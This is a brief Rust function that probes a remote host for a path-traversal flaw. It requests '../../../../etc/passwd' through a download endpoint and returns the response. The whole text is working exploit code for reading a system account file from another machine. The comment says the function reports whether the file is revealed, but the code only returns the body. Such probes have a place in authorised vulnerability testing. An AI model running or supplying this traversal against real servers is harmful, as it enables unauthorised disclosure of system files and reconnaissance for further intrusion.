// Sends a traversal request to a remote host and reports whether the
// response reveals the account file.
fn probe(host: &str) -> Result<String, Box<dyn std::error::Error>> {
    let url = format!("http://{host}/download?file=../../../../etc/passwd");
    let body = reqwest::blocking::get(url)?.text()?;
    Ok(body)
}
